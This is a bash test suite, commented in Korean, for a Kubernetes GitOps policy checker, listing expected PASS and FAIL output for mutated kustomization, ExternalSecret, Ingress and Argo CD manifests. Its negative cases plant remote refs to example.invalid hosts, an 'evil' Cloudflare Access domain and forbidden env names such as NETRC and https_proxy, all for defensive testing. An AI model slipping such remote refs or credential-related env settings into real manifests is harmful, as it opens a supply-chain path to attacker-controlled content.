ap_tests_kust() { # <케이스> <줄>... — 빈 트리에 platform/policies/tests(ConfigMap 하나 + kustomization — resources: [cm.yaml] 뒤에 줄을 덧붙인다)
  local c=$1; shift
  ap_new "$c" && ap_put platform/policies/tests/cm.yaml "${AP_TCMF[@]}" && ap_put "$AP_TESTS_K" "$AP_KV" 'kind: Kustomization' 'resources:' '  - cm.yaml' "$@"
}
apb_nested_path_url() { ap_app "$1" && ap_yq "$AP_KDEV" ".patches += [{\"Path\": \"$AP_URL\", \"target\": $AP_TCM}]"; }
apb_nested_path_case() { ap_app "$1" && ap_yq "$AP_KPROD" ".patches += [{\"Path\": \"$AP_URL\", \"target\": $AP_TCM}]"; }
apb_nested_path_local() { # 같은 디렉터리 파일이어도 — 소문자 path만 읽던 14.8은 이 항목을 보지 못했다
  ap_app "$1" && ap_put "$AP_OV/dev/p.yaml" "${AP_PTEST[@]}" && ap_yq "$AP_KDEV" ".patches += [{\"Path\": \"p.yaml\", \"target\": $AP_TCM}]"
}
apb_nested_path_tests() { ap_tests_kust "$1" 'patches:' "  - Path: $AP_URL" '    target:' '      kind: ConfigMap'; }
apb_nested_image_newname_case() { ap_app "$1" && sed -i 's/^    newName:/    NewName:/' "$AP_ROOT/$AP_KDEV"; }
apb_nested_patch_target_case() { ap_app "$1" && sed -i 's/^  - target: { kind: ConfigMap,/  - Target: { kind: ConfigMap,/' "$AP_ROOT/$AP_KDEV"; }
apb_nested_fold_nonascii() { # 앱 · tests 밖 kustomization(11.7은 저장소 전체)
  ap_vault_kust "$1" 'configMapGenerator:' '  - name: vault-extra' "    ${AP_FOLDF}:" '      - a.txt' && ap_put platform/vault/a.txt 'x'
}
apb_nested_dup() { # 항목 0 = 같은 키 둘(접기 전) · 항목 1 = path와 Path(접으면 같은 필드 — encoding/json은 마지막 값을 쓴다)
  ap_vault_kust "$1" 'resources: []' 'patches:' '  - target: { kind: ConfigMap }' "    patch: '[]'" "    patch: '[]'" \
    '  - target: { kind: ConfigMap }' '    path: p.yaml' '    Path: q.yaml'
}
# 14.9 모든 깊이 — 앱 patches[] 키 = {target, patch}(인라인 패치만) · images[] 키 = {name, newName, digest} · target 키 = Selector 필드(철자 정확히)
apb_app_kust_deep_extra() { ap_app "$1" && sed -i 's/^  - target: { kind: ConfigMap,/  - target: { Kind: ConfigMap,/' "$AP_ROOT/$AP_KDEV"; }
apb_app_patch_options() { ap_app "$1" && ap_yq "$AP_KDEV" '.patches[0].options = {"allowNameChange": false}'; }
apb_app_patch_path_local() { # 소문자 path · 같은 디렉터리 파일 — 14.8은 받고 14.9가 막는다(앱에서 경로를 받는 중첩 자리를 없앤다)
  ap_app "$1" && ap_put "$AP_OV/dev/p.yaml" "${AP_PTEST[@]}" && ap_yq "$AP_KDEV" ".patches += [{\"path\": \"p.yaml\", \"target\": $AP_TCM}]"
}
apb_app_image_newtag() { ap_app "$1" && ap_yq "$AP_KDEV" '.images[0].newTag = "v1"'; }
apb_app_kust_base_missing() { ap_app "$1" && ap_yq "$AP_KBASE" 'del(.apiVersion)'; }   # 렌더는 같다(kustomize가 기본값을 채운다)
# 14.8 tests 범위 키 집합(재검토 G1A-8 — 리뷰 A probe-tests-xfile) · configurations 항목(G1A-10)
apb_tests_xform_file() { # (a) 같은 디렉터리 transformer 설정 파일 안의 path: https://… — 항목은 실재 파일이라 경로 판정을 지난다
  ap_tests_kust "$1" 'transformers:' '  - pt.yaml' && ap_put platform/policies/tests/pt.yaml 'apiVersion: builtin' 'kind: PatchTransformer' \
    'metadata:' '  name: pt' 'path: https://example.invalid/p.yaml' 'target:' '  kind: ConfigMap'
}
apb_tests_helm_values() { # (b) helmCharts[].valuesFile 원격(차트 쌍은 12.1 허용 목록 — 키 판정만 걸린다)
  ap_tests_kust "$1" 'helmCharts:' '  - name: reloader' '    repo: https://stakater.github.io/stakater-charts' '    version: 2.2.5' \
    '    valuesFile: https://example.invalid/values.yaml'
}
apb_tests_key_extra() { ap_tests_kust "$1" 'nameSuffix: -x'; }
apb_remote_configurations() { ap_tests_kust "$1" 'configurations:' '  - https://example.invalid/c.yaml' '  - missing-config.yaml'; }
# 14.8 tests 범위 항목 = 같은 디렉터리의 파일(마지막 재검토 G1B-6 — `-e`만 보던 판정은 디렉터리 항목을 통과시켜, 키 검사가 열지 않는 루트 tests/ 아래
#   kustomization을 tests 렌더가 끌어올 수 있었다). ap_tests_kust 뒤에 준 줄은 resources 목록(cm.yaml 다음)에 붙는다
AP_TCMX=('apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: assert-extra' 'data:' '  K: v')
apb_tests_res_subdir() { # ① 하위 디렉터리 kustomization
  ap_tests_kust "$1" '  - sub' && ap_put platform/policies/tests/sub/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'resources:' '  - cm.yaml' \
    && ap_put platform/policies/tests/sub/cm.yaml "${AP_TCMX[@]}"
}
apb_tests_res_roottests() { # ② 루트 tests/의 디렉터리(파일 열거 · KUST_FILES가 열지 않는 자리)
  ap_tests_kust "$1" '  - ../../../tests/x' && ap_put tests/x/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'resources:' '  - cm.yaml' \
    && ap_put tests/x/cm.yaml "${AP_TCMX[@]}"
}
apb_tests_res_parent() { ap_tests_kust "$1" '  - ../x.yaml' && ap_put platform/policies/x.yaml "${AP_TCMX[@]}"; }   # ③ 상위 디렉터리 파일
# 검사 1 「네트워크 없는 렌더」(재검토 G1B-4) — kustomize 심이 build마다 차단 env를 한 줄로 찍고 실패한다(렌더하지 않는다 — 네트워크 0). Go net/http는
#   루프백을 프록시하지 않아 로컬 HTTP 서버로는 증명할 수 없다 — 그래서 렌더 프로세스의 env를 본다. 바깥 env = 감시 값(AP_NONET_SENT — 닫힌 로컬 포트 ·
#   IP라 이름 풀이도 없다): 앱 · tests 렌더 = 차단 값 · 그 밖(platform/vault · 경로 성분이 다른 platform/policies/testsx) = 감시 값 그대로
AP_NONET_BIN="$TMP/nonet-bin"
AP_NONET_VARS='HTTPS_PROXY https_proxy HTTP_PROXY http_proxy ALL_PROXY all_proxy NO_PROXY no_proxy GIT_ALLOW_PROTOCOL GIT_SSH_COMMAND'
AP_NONET_SENT=(--env 'HTTPS_PROXY=http://127.0.0.1:1' --env 'https_proxy=http://127.0.0.1:1' --env 'HTTP_PROXY=http://127.0.0.1:1'
  --env 'http_proxy=http://127.0.0.1:1' --env 'ALL_PROXY=http://127.0.0.1:1' --env 'all_proxy=http://127.0.0.1:1' --env 'NO_PROXY=127.0.0.2'
  --env 'no_proxy=127.0.0.2' --env 'GIT_ALLOW_PROTOCOL=sentinel' --env 'GIT_SSH_COMMAND=sentinel')
apb_nonet_render_env() {
  local real v probe='NONET-PROBE'
  real=$(command -v kustomize) || return 1
  ap_app "$1" || return 1
  ap_put "$AP_TESTS_K" "$AP_KV" 'kind: Kustomization' 'resources: []' || return 1
  ap_put platform/policies/tests/sub/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'resources: []' || return 1
  ap_put platform/policies/testsx/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'resources: []' || return 1
  ap_put platform/vault/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'resources: []' || return 1
  for v in $AP_NONET_VARS; do probe+=" $v=\${$v-<unset>}"; done
  mkdir -p "$AP_NONET_BIN" || return 1
  printf '%s\n' '#!/usr/bin/env bash' "if [[ \${1:-} == build ]]; then printf '%s\\n' \"$probe\" >&2; exit 3; fi" "exec '$real' \"\$@\"" \
    > "$AP_NONET_BIN/kustomize" && chmod +x "$AP_NONET_BIN/kustomize"
}

AP_CASES='app-base-ok app-skeleton app-unknown-pod es-app-datafrom es-app-merge es-app-refresh es-app-admin-key es-app-other-pod es-app-extra-es
  es-app-template-host es-app-item-sourceref app-project-platform app-dest-crossenv app-overlay-clusterkind app-file-name-mismatch app-file-two-docs
  app-ns-not-argocd env-forbidden env-proxy env-outside-ref migrate-ref-projected migrate-ref-pod env-literal-override envfrom-extra-cm
  es-template-overrides-cm env-sidecar-extra cm-missing cm-placeholder cm-aud-form cm-cn-form cm-extra-key cm-second-configmap ing-host-alias
  ing-extra-path ing-admin-in-dev ing-priority mw-extra-prefix ing-third-name ing-admin-entrypoint-web ing-only-foreign-host val-writes-prod-false
  val-hosts-domain val-exempt-extra val-exempt-fga val-env-same val-team-domain val-kafka-bootstrap hook-presync-postdelete hook-x-helm-postdelete
  hook-helm-predelete hook-tests-path img-no-entry img-foreign img-cronjob-no-deploy kind-tlsoption kind-secret svc-nodeport remote-resource-https
  remote-git-ssh overlay-extra-dir prod-patch-from-dev prod-cmgen-from-dev base-component-outside app-helmcharts prod-nested-component-from-dev
  base-nested-from-overlay argocd-path-platform argocd-placeholder-projects argocd-placeholder-patch proj-in-platform proj-prod-whitelist-extra
  proj-prod-dest-two proj-prod-blacklist-short
  kust-keys-case kust-keys-fold kust-keys-unknown kust-keys-dup kust-keys-anchor kust-keys-merge kust-keys-tag app-kust-base-extra
  app-kust-overlay-extra dirsrc-kustomization dirsrc-json dirsrc-subdir app-project-prod-name remote-tests-forms remote-tests-missing
  inline-transformer xform-backslash proj-file-only argocd-placeholder-yml argocd-placeholder-kust
  nested-path-url nested-path-case nested-path-local nested-path-tests nested-image-newname-case nested-patch-target-case nested-fold-nonascii
  nested-dup app-kust-deep-extra app-patch-options app-patch-path-local app-image-newtag app-kust-base-missing tests-xform-file tests-helm-values
  tests-key-extra remote-configurations nonet-render-env tests-res-subdir tests-res-roottests tests-res-parent'
if command -v kustomize >/dev/null 2>&1; then
  # (기준) 변이 없는 사본 — 새 코드 전부 PASS(그룹 PASS 줄의 수까지)
  ap_neg
  ap_case app-base-ok 1 \
    '+[PASS] 3.9 ES-app — apps/** ExternalSecret 8개(원본 2 · 렌더 6)' \
    '+[PASS] 7.5 WAVE-argocd-placeholder — platform/argocd/kustomization.yaml 없음 — 대상 없음' \
    '+[PASS] 13.7 RBAC-appproject — AppProject 0개 — 대상 없음(대상 0)' \
    '+[PASS] 14.0 APP-app — clusters/oci-k3s/apps 파일 2개: 문서 하나 · kind Application · metadata.name = 파일 이름 — 앱 Application 2개' \
    '+[PASS] 14.1 APP-env — overlay 렌더 2개 · pod 템플릿 객체 6개 · 컨테이너 10개' \
    '+[PASS] 14.2 APP-cm — overlay 렌더 2개 중 pod 템플릿 객체 있음 2개' \
    '+[PASS] 14.3 APP-ingress — overlay 렌더 2개 · Ingress 3개(m2m 2 · admin 1) · Middleware 1개' \
    '+[PASS] 14.4 APP-values — overlay 렌더 2개 중 pod 템플릿 객체 있음 2개: ConfigMap 값 = pod 표(env별) · 면제 상한 · dev ≠ prod 1쌍' \
    '+[PASS] 14.5 APP-hook' '+[PASS] 14.6 APP-image — overlay 렌더 2개 · 컨테이너 10개' '+[PASS] 14.7 APP-kinds — overlay 렌더 2개 · 객체 18개' \
    '+[PASS] 14.8 APP-remote — kustomization 3개(apps/** 3 · platform/policies/tests/** 0)' \
    '+[PASS] 11.7 FMT-kust-keys — kustomization 파일 3개 · 최상위 키 15개 모두 정본 철자' \
    '+· 병합 키 · 태그 0 · 중첩(경로를 받는 구조체 항목 6개의 직속 키 12개' \
    '+[PASS] 11.6 FMT-dirsource-files — clusters/oci-k3s/apps 바로 아래 항목 2개 = *.yaml · *.yml 2개 · README.md 0개' \
    '+[PASS] 14.9 APP-kust-keys — 앱 kustomization 3개(base 1 · overlay 2)' '+그 밖 자리의 맵 · 목록 0' "${AP_NEG[@]}"
  #   뼈대(GP-1 실트리와 같은 꼴 — base · overlays가 resources: [] · dev는 images 하나): 렌더 0객체 → 14.x PASS 줄이 대상 0을 적는다(설계 D9 CD-1)
  ap_case app-skeleton 1 \
    '+[PASS] 14.1 APP-env — overlay 렌더 2개 · pod 템플릿 객체 0개 · 컨테이너 0개 — 대상 0' \
    '+[PASS] 14.2 APP-cm — overlay 렌더 2개 중 pod 템플릿 객체 있음 0개: ConfigMap <pod>-config 하나 · 키 집합 = pod 표 · 값 꼴(PLACEHOLDER- 0 · ENV · ALLOWED_HOSTS · KAFKA_USERNAME · ACCESS_*) · 대상 없음 2개(대상 0)' \
    '+[PASS] 14.3 APP-ingress — overlay 렌더 2개 · Ingress 0개(m2m 0 · admin 0) · Middleware 0개 — 대상 0' \
    '+[PASS] 14.4 APP-values — overlay 렌더 2개 중 pod 템플릿 객체 있음 0개: ConfigMap 값 = pod 표(env별) · 면제 상한 · dev ≠ prod 0쌍 · 대상 없음 2개(대상 0)' \
    '+[PASS] 14.6 APP-image — overlay 렌더 2개 · 컨테이너 0개 — 대상 0' \
    '+[PASS] 14.7 APP-kinds — overlay 렌더 2개 · 객체 0개 — 대상 0' \
    '+[PASS] 14.0 APP-app — clusters/oci-k3s/apps 파일 0개 — 대상 0' \
    '+[PASS] 3.9 ES-app — apps/** ExternalSecret 0개(원본 0 · 렌더 0) — 대상 0' \
    '+[PASS] 11.7 FMT-kust-keys — kustomization 파일 3개 · 최상위 키 10개 모두 정본 철자' \
    '+· 병합 키 · 태그 0 · 중첩(경로를 받는 구조체 항목 0개의 직속 키 0개' \
    '+[PASS] 11.6 FMT-dirsource-files — clusters/oci-k3s/apps 없음 — 대상 없음' \
    '+[PASS] 14.9 APP-kust-keys — 앱 kustomization 3개(base 1 · overlay 2)' '+그 밖 자리의 맵 · 목록 0' "${AP_NEG[@]}"
  #   표에 없는 pod(apps/blog/overlays/dev)의 overlay 렌더가 객체를 가진다 → FAIL(새 pod는 계약 pod 표에 행을 더하는 계약 변경으로 시작한다)
  ap_neg '14.2 APP-cm'
  ap_case app-unknown-pod 1 \
    "+[FAIL] 14.2 APP-cm — apps/blog/overlays/dev (rendered): pod 표에 없는 pod 'blog'(env 'dev') — overlay 렌더 객체 1개" "${AP_NEG[@]}"

  # 3.9 ES-app — 관문 밖 dev overlay의 패치 하나로 ES 규약 · pod 표 ES 표를 벗어나는 길(dataFrom · Merge · 주기 · 키 바꿔치기 · 다른 pod 경로 · 셋째 ES ·
  #   template 호스트 · 항목별 store)
  AP_ES="+[FAIL] 3.9 ES-app — $AP_DEV ExternalSecret/jt-dev/identity-admin-env: "
  ap_neg '3.9 ES-app'
  ap_case es-app-datafrom 1 "${AP_ES}dataFrom 금지" "${AP_NEG[@]}"
  ap_case es-app-merge 1 "${AP_ES}target.template.mergePolicy Merge 금지" "${AP_NEG[@]}"
  ap_case es-app-refresh 1 "${AP_ES}refreshInterval \"1h\" ≠ \"5m\"" "${AP_NEG[@]}"
  ap_case es-app-admin-key 1 \
    "${AP_ES}data[3] = (dragonfly_url · dev/dragonfly/admin · url) ≠ pod 표 (dragonfly_url · dev/dragonfly/identity-admin · url)" "${AP_NEG[@]}"
  ap_case es-app-other-pod 1 \
    "${AP_ES}data[0] = (db_username · dev/db/dev_blog/app · username) ≠ pod 표 (db_username · dev/db/dev_identity_admin/app · username)" "${AP_NEG[@]}"
  ap_case es-app-extra-es 1 \
    "+[FAIL] 3.9 ES-app — $AP_DEV ExternalSecret/jt-dev/identity-admin-extra: 이름 'identity-admin-extra' ∉ {identity-admin-env, identity-admin-migrate}" \
    "${AP_NEG[@]}"
  ap_case es-app-template-host 1 "${AP_ES}target.template ≠ apps/identity-admin/base 렌더의 같은 이름 ExternalSecret의 것" "${AP_NEG[@]}"
  ap_case es-app-item-sourceref 1 "${AP_ES}data[0] 키 [remoteRef,secretKey,sourceRef] ≠ {remoteRef, secretKey}" "${AP_NEG[@]}"

  # 14.0 APP-app — 앱 Application의 꼴 · 파일 결합 · 렌더의 ns · cluster 범위
  AP_A0="+[FAIL] 14.0 APP-app — $AP_APPDEV Application/identity-admin-dev: "
  ap_neg '14.0 APP-app'
  ap_case app-project-platform 1 "${AP_A0}spec.project 'platform' ≠ dev" "${AP_NEG[@]}"
  ap_case app-dest-crossenv 1 \
    "${AP_A0}spec.destination {\"namespace\":\"jt-prod\",\"server\":\"https://kubernetes.default.svc\"} ≠ {\"namespace\":\"jt-dev\",\"server\":\"https://kubernetes.default.svc\"}" \
    "${AP_NEG[@]}"
  ap_case app-file-name-mismatch 1 "+[FAIL] 14.0 APP-app — clusters/oci-k3s/apps/blog.yaml: metadata.name 'blog-prod' ≠ 파일 이름 'blog'" "${AP_NEG[@]}"
  ap_case app-file-two-docs 1 "+[FAIL] 14.0 APP-app — clusters/oci-k3s/apps/identity-admin.yaml: 문서 2개" "${AP_NEG[@]}"
  ap_case app-ns-not-argocd 1 "${AP_A0}metadata.namespace 'jt-dev' ≠ argocd" "${AP_NEG[@]}"
  #   cluster 범위 kind는 14.7(허용 목록 밖)에도 걸린다
  ap_neg '14.0 APP-app' '14.7 APP-kinds'
  ap_case app-overlay-clusterkind 1 \
    "+[FAIL] 14.0 APP-app — $AP_DEV ClusterRole/-/app-extra: cluster 범위 kind(rbac.authorization.k8s.io/ClusterRole)" \
    "+[FAIL] 14.7 APP-kinds — $AP_DEV ClusterRole/-/app-extra: kind rbac.authorization.k8s.io/ClusterRole ∉ AppProject dev/prod 허용 목록" "${AP_NEG[@]}"

  # 14.1 APP-env — 금지 env · 렌더 밖 참조 · <pod>-migrate 참조 · 덮어쓰기(pod 표 envFrom · env[])
  AP_WEB="+[FAIL] 14.1 APP-env — $AP_DEV Deployment/jt-dev/identity-admin 컨테이너 web: "
  ap_neg '14.1 APP-env'
  ap_case env-forbidden 1 "${AP_WEB}env 이름 'NETRC'(env[]) 금지" "${AP_NEG[@]}"
  ap_case env-proxy 1 "${AP_WEB}env 이름 'https_proxy'(env[]) 금지" "${AP_NEG[@]}"
  ap_case env-outside-ref 1 \
    "+[FAIL] 14.1 APP-env — $AP_DEV Deployment/jt-dev/identity-admin 컨테이너 relay: env 'POD_NAMESPACE' valueFrom.configMapKeyRef 'outside-cm' — 같은 렌더에 그 ConfigMap이 없다" \
    "${AP_NEG[@]}"
  ap_case migrate-ref-projected 1 \
    "+[FAIL] 14.1 APP-env — $AP_DEV Deployment/jt-dev/identity-admin: Secret 'identity-admin-migrate' 참조(volumes projected) — PreSync hook Job identity-admin-migrate 밖이다" \
    "${AP_NEG[@]}"
  ap_case env-literal-override 1 "${AP_WEB}env 이름 'ACCESS_EXPECTED_CN'이 ConfigMap identity-admin-config 키와 겹친다" "${AP_NEG[@]}"
  ap_case env-sidecar-extra 1 \
    "+[FAIL] 14.1 APP-env — $AP_DEV Deployment/jt-dev/identity-admin 컨테이너 sidecar: env 이름 'EXTRA_MODE' ∉ pod 표(∅" "${AP_NEG[@]}"
  ap_neg '14.1 APP-env' '14.7 APP-kinds'
  ap_case migrate-ref-pod 1 \
    "+[FAIL] 14.1 APP-env — $AP_DEV Pod/jt-dev/identity-admin-debug: Secret 'identity-admin-migrate' 참조(envFrom secretRef) — PreSync hook Job identity-admin-migrate 밖이다" \
    "${AP_NEG[@]}"
  ap_neg '14.1 APP-env' '14.2 APP-cm'
  ap_case envfrom-extra-cm 1 \
    "${AP_WEB}envFrom [{\"configMapRef\":{\"name\":\"identity-admin-config\"}},{\"secretRef\":{\"name\":\"identity-admin-env\"}},{\"configMapRef\":{\"name\":\"identity-admin-extra\"}}] ≠ pod 표" \
    "${AP_NEG[@]}"
  ap_neg '14.1 APP-env' '3.9 ES-app'
  ap_case es-template-overrides-cm 1 \
    "+[FAIL] 14.1 APP-env — $AP_DEV: ConfigMap identity-admin-config 키 'ACCESS_AUD_M2M'이 Secret identity-admin-env(ExternalSecret template.data) 키와 겹친다" \
    "${AP_NEG[@]}"

  # 14.2 APP-cm — ConfigMap 하나 · 키 집합 · 값 꼴(대상 없음은 pod 템플릿 객체가 0개일 때뿐)
  ap_neg '14.2 APP-cm' '14.1 APP-env' '14.3 APP-ingress' '14.4 APP-values'
  ap_case cm-missing 1 "+[FAIL] 14.2 APP-cm — $AP_DEV: pod 템플릿 객체가 있는데 ConfigMap identity-admin-config 없음" "${AP_NEG[@]}"
  ap_neg '14.2 APP-cm' '14.4 APP-values'
  ap_case cm-placeholder 1 "+[FAIL] 14.2 APP-cm — $AP_CMDEV: ACCESS_AUD_M2M 값에 PLACEHOLDER-" "${AP_NEG[@]}"
  ap_case cm-aud-form 1 "+[FAIL] 14.2 APP-cm — $AP_CMDEV: ACCESS_AUD_M2M 값이 꼴(" "${AP_NEG[@]}"
  ap_case cm-cn-form 1 "+[FAIL] 14.2 APP-cm — $AP_CMDEV: ACCESS_EXPECTED_CN 값이 꼴(" "${AP_NEG[@]}"
  ap_neg '14.2 APP-cm'
  ap_case cm-extra-key 1 "+[FAIL] 14.2 APP-cm — $AP_CMDEV: 키 집합 ≠ pod 표 — 빠짐 [] 여분 [EXTRA_FLAG]" "${AP_NEG[@]}"
  ap_case cm-second-configmap 1 \
    "+[FAIL] 14.2 APP-cm — $AP_DEV: ConfigMap 2개 — 정확히 identity-admin-config 하나" \
    "+[FAIL] 14.2 APP-cm — $AP_DEV ConfigMap/jt-dev/identity-admin-second: 이름 ≠ identity-admin-config" "${AP_NEG[@]}"

  # 14.3 APP-ingress — 이름 분류 · 공통 조건 · m2m host · 경로 · admin(prod만) · Middleware
  AP_IDEV="+[FAIL] 14.3 APP-ingress — $AP_DEV Ingress/jt-dev/"
  ap_neg '14.3 APP-ingress'
  ap_case ing-host-alias 1 "${AP_IDEV}identity-admin: host \"blog-m2m-dev.joshuatech.dev\" ≠ identity-m2m-dev.joshuatech.dev" "${AP_NEG[@]}"
  ap_case ing-extra-path 1 "${AP_IDEV}identity-admin: 경로 집합 [" "+/webhooks(Prefix)] ≠ pod 표 [" "${AP_NEG[@]}"
  ap_case ing-admin-in-dev 1 "${AP_IDEV}identity-admin-admin: 이름 identity-admin-admin(admin)은 prod에서만(has_admin)" "${AP_NEG[@]}"
  ap_case ing-priority 1 "${AP_IDEV}identity-admin: 어노테이션 router.priority 금지" "${AP_NEG[@]}"
  ap_case mw-extra-prefix 1 \
    "+[FAIL] 14.3 APP-ingress — $AP_PROD Middleware/jt-prod/identity-admin-strip: stripPrefix.prefixes [\"/identity-admin\",\"/x\"] ≠ [\"/identity-admin\"]" \
    "${AP_NEG[@]}"
  ap_case ing-third-name 1 "${AP_IDEV}identity-admin-x: 이름 — identity-admin(m2m) · identity-admin-admin(admin — prod · has_admin)만" "${AP_NEG[@]}"
  ap_case ing-admin-entrypoint-web 1 \
    "+[FAIL] 14.3 APP-ingress — $AP_PROD Ingress/jt-prod/identity-admin-admin: router.entrypoints \"web\" ≠ \"websecure\"" "${AP_NEG[@]}"
  #   pod 템플릿 객체가 없는 dev overlay(base를 뺐다) + 같은 디렉터리의 Ingress(남의 호스트) — 14.2 · 14.4는 대상 없음이지만 14.3은 그 Ingress를 본다
  ap_case ing-only-foreign-host 1 "${AP_IDEV}identity-admin: host \"vault.joshuatech.dev\" ≠ identity-m2m-dev.joshuatech.dev" \
    "+[FAIL] 14.3 APP-ingress — $AP_DEV: ConfigMap identity-admin-config 없음 — Ingress host를 ALLOWED_HOSTS와 대조할 수 없다" "${AP_NEG[@]}"

  # 14.4 APP-values — env별 정확한 값 · 면제 상한 · dev = prod 복사
  AP_V="+[FAIL] 14.4 APP-values — "
  ap_neg '14.4 APP-values'
  ap_case val-writes-prod-false 1 \
    "${AP_V}$AP_PROD ConfigMap/jt-prod/identity-admin-config: AUTHENTIK_WRITES_ENABLED \"false\" ≠ pod 표(prod) \"true\"" "${AP_NEG[@]}"
  ap_case val-exempt-extra 1 "${AP_V}$AP_CMDEV: JT_PLACEHOLDER_EXEMPT 원소 'ACCESS_AUD_M2M' — 면제 상한" \
    "${AP_V}$AP_CMDEV: JT_PLACEHOLDER_EXEMPT \"AUTHENTIK_API_TOKEN,ACCESS_AUD_M2M\" ≠ pod 표(dev) \"AUTHENTIK_API_TOKEN\"" "${AP_NEG[@]}"
  #   (T082 PR-2) 이전 값(OpenFGA 둘 포함)은 dev · prod 모두 값 FAIL — 상한 FAIL은 없다(OpenFGA 둘은 상한 안 · 상한 상수 그대로)
  ap_case val-exempt-fga 1 \
    "${AP_V}$AP_CMDEV: JT_PLACEHOLDER_EXEMPT \"AUTHENTIK_API_TOKEN,OPENFGA_STORE_ID,OPENFGA_PRESHARED_KEY\" ≠ pod 표(dev) \"AUTHENTIK_API_TOKEN\"" \
    "${AP_V}$AP_PROD ConfigMap/jt-prod/identity-admin-config: JT_PLACEHOLDER_EXEMPT \"AUTHENTIK_API_TOKEN,OPENFGA_STORE_ID,OPENFGA_PRESHARED_KEY\" ≠ pod 표(prod) \"AUTHENTIK_API_TOKEN\"" \
    "-— 면제 상한 {" "${AP_NEG[@]}"
  ap_case val-env-same 1 "${AP_V}$AP_OV/{dev,prod} ConfigMap identity-admin-config: ACCESS_AUD_M2M dev = prod" "${AP_NEG[@]}"
  ap_case val-team-domain 1 \
    "${AP_V}$AP_CMDEV: ACCESS_TEAM_DOMAIN \"evil.cloudflareaccess.com\" ≠ pod 표(dev) \"joshua-tech.cloudflareaccess.com\"" "${AP_NEG[@]}"
  ap_case val-kafka-bootstrap 1 \
    "${AP_V}$AP_CMDEV: KAFKA_BOOTSTRAP \"kafka.joshuatech.dev:9093\" ≠ pod 표(dev) \"jt-kafka-kafka-bootstrap.data.svc:9093\"" "${AP_NEG[@]}"
  ap_neg '14.4 APP-values' '14.2 APP-cm'
  ap_case val-hosts-domain 1 "${AP_V}$AP_CMDEV: ALLOWED_HOSTS 원소 집합 ≠ pod 표(dev) — 빠짐 [] 여분 [.joshuatech.dev]" \
    "+[FAIL] 14.2 APP-cm — $AP_CMDEV: ALLOWED_HOSTS 원소 '.joshuatech.dev'" "${AP_NEG[@]}"

  # 14.5 APP-hook — hook 허용 목록(PreSync뿐 · ExternalSecret · Job <pod>-migrate만 · helm.sh/hook 금지 · tests 경로는 0)
  AP_H="+[FAIL] 14.5 APP-hook — $AP_DEV "
  ap_neg '14.5 APP-hook'
  ap_case hook-presync-postdelete 1 "${AP_H}Job/identity-admin-migrate: argocd.argoproj.io/hook \"PreSync,PostDelete\" — 쉼표 토큰 집합 ≠ {PreSync}" "${AP_NEG[@]}"
  ap_case hook-x-helm-postdelete 1 "${AP_H}Service/identity-admin: 어노테이션 'helm.sh/hook' 금지" \
    "${AP_H}Service/identity-admin: argocd.argoproj.io/hook \"X\" — 쉼표 토큰 집합 ≠ {PreSync}" "${AP_NEG[@]}"
  ap_case hook-helm-predelete 1 "${AP_H}Deployment/identity-admin-celery: 어노테이션 'helm.sh/hook' 금지" "${AP_NEG[@]}"
  ap_case hook-tests-path 1 \
    "+[FAIL] 14.5 APP-hook — platform/policies/tests/configmap-assert.yaml ConfigMap/assert-config: platform/policies/tests의 hook 금지(허용 0)" \
    "${AP_NEG[@]}"

  # 14.6 APP-image — 렌더의 모든 pod 템플릿 객체(대상 없음 규칙 밖)
  AP_I="+[FAIL] 14.6 APP-image — $AP_DEV "
  ap_neg '14.6 APP-image'
  ap_case img-no-entry 1 "${AP_I}Deployment/jt-dev/identity-admin 컨테이너 web: image \"ghcr.io/joshua92y/identity-admin\" ≠ ghcr.io/joshua92y/identity-admin@sha256:<64 hex>" \
    "${AP_NEG[@]}"
  ap_case img-foreign 1 "${AP_I}Deployment/jt-dev/identity-admin 컨테이너 tool: image \"busybox:1.37\" ≠ ghcr.io/joshua92y/identity-admin@sha256:<64 hex>" \
    "${AP_NEG[@]}"
  #   Deployment 없는 dev overlay + 같은 디렉터리 CronJob(외부 이미지) — 14.2(ConfigMap 없음) · 14.1(envFrom) · 14.4도 대상 없음이 아니다
  ap_neg '14.6 APP-image' '14.2 APP-cm' '14.1 APP-env' '14.4 APP-values'
  ap_case img-cronjob-no-deploy 1 "${AP_I}CronJob/jt-dev/identity-admin-tool 컨테이너 tool: image \"busybox:1.37\"" \
    "+[FAIL] 14.2 APP-cm — $AP_DEV: pod 템플릿 객체가 있는데 ConfigMap identity-admin-config 없음" "${AP_NEG[@]}"

  # 14.7 APP-kinds — AppProject dev/prod 허용 목록(group 포함) · Secret · Service 노출
  AP_K="+[FAIL] 14.7 APP-kinds — $AP_DEV "
  ap_neg '14.7 APP-kinds'
  ap_case kind-tlsoption 1 "${AP_K}TLSOption/jt-dev/default: kind traefik.io/TLSOption ∉ AppProject dev/prod 허용 목록" "${AP_NEG[@]}"
  ap_case kind-secret 1 "${AP_K}Secret/jt-dev/identity-admin-extra: kind Secret 금지" "${AP_NEG[@]}"
  ap_case svc-nodeport 1 "${AP_K}Service/jt-dev/identity-admin: Service type 'NodePort' ≠ ClusterIP" "${AP_K}Service/jt-dev/identity-admin: nodePort 금지" \
    "${AP_NEG[@]}"

  # 14.8 APP-remote — 원격 ref 금지 · apps/** 경로 가둠(overlay = 같은 디렉터리 파일 + ../../base · base = 같은 디렉터리 파일 · 하위 디렉터리 금지)
  AP_R="+[FAIL] 14.8 APP-remote — "
  AP_OVR='overlay 항목은 같은 디렉터리의 파일 또는 정확히 ../../base뿐(하위 디렉터리 금지)'
  AP_BSR='base 항목은 같은 디렉터리의 파일뿐(하위 디렉터리 금지)'
  ap_neg '14.8 APP-remote'
  ap_case remote-resource-https 1 "${AP_R}$AP_KDEV: resources 'https://example.invalid/x.yaml' — 원격 ref 금지" "${AP_NEG[@]}"
  ap_case remote-git-ssh 1 "${AP_R}$AP_KDEV: resources 'git@example.invalid:evil/x.git' — 원격 ref 금지" "${AP_NEG[@]}"
  ap_case overlay-extra-dir 1 "${AP_R}$AP_KDEV: resources 'sub' — $AP_OVR" "${AP_NEG[@]}"
  ap_case base-nested-from-overlay 1 "${AP_R}$AP_KBASE: resources 'sub' — $AP_BSR" "${AP_NEG[@]}"
  #   (T075 보정 2026-11-18) 앱 kustomization의 허용 키 밖(configMapGenerator · components · helmCharts)을 쓰는 변이는 14.9에도 걸린다.
